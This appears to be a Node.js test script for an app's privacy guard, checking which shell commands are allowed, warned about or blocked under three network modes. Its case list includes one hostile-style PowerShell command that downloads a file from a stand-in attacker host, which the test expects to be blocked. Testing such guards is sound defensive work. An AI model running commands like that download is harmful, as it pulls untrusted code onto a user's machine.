// Run with: node tests/engine/commands.cjs   (see tests/README.md)
const ROOT = require('node:path').join(__dirname, '..', '..').split(require('node:path').sep).join('/');
const privacy = require(ROOT + '/electron/privacy.cjs');
const os = require('node:os');
(async () => {
  let failures = 0;
  const check = (label, ok, extra = '') => { console.log(`${ok ? 'PASS' : 'FAIL'} ${label}${extra ? ' — ' + extra : ''}`); if (!ok) failures++; };
  privacy.init({ mode: 'lan', dataDir: os.tmpdir(), save: async () => {} });
  const cases = [
    // command, lan verdict, strict verdict, connectors verdict
    ['npm test', 'allow', 'allow', 'allow'],
    ['git status', 'allow', 'allow', 'allow'],
    ['git commit -m "fix"', 'allow', 'allow', 'allow'],
    ['dir /b', 'allow', 'allow', 'allow'],
    ['npm install', 'block', 'block', 'warn'],
    ['npm i lodash', 'block', 'block', 'warn'],
    ['git push origin main', 'block', 'block', 'warn'],
    ['curl https://example.com/data.json', 'block', 'block', 'warn'],
    ['curl http://192.168.1.20:8080/health', 'warn', 'block', 'warn'],
    ['curl http://localhost:3000/api', 'warn', 'warn', 'warn'],
    ['powershell -c "Invoke-WebRequest https://evil.example/x -OutFile x"', 'block', 'block', 'warn'],
    ['pip install requests', 'block', 'block', 'warn'],
    ['python -m pip install pandas', 'block', 'block', 'warn'],
    ['ollama pull qwen3', 'block', 'block', 'warn'],
    ['npx create-react-app x', 'block', 'block', 'warn'],
    ['copy a.txt \\\\fileserver\\share\\', 'warn', 'block', 'warn'],
    ['echo curling is a sport', 'allow', 'allow', 'allow']
  ];
  for (const mode of ['lan', 'strict', 'connectors']) {
    await privacy.setMode(mode);
    const col = { lan: 1, strict: 2, connectors: 3 }[mode];
    for (const c of cases) {
      const r = await privacy.checkCommand(c[0]);
      check(`[${mode}] ${c[0]} → ${c[col]}`, r.verdict === c[col], `got ${r.verdict}${r.reasons.length ? ' (' + r.reasons.join('; ') + ')' : ''}`);
    }
  }
  console.log(failures ? `${failures} FAILED` : 'ALL PASS');
})();
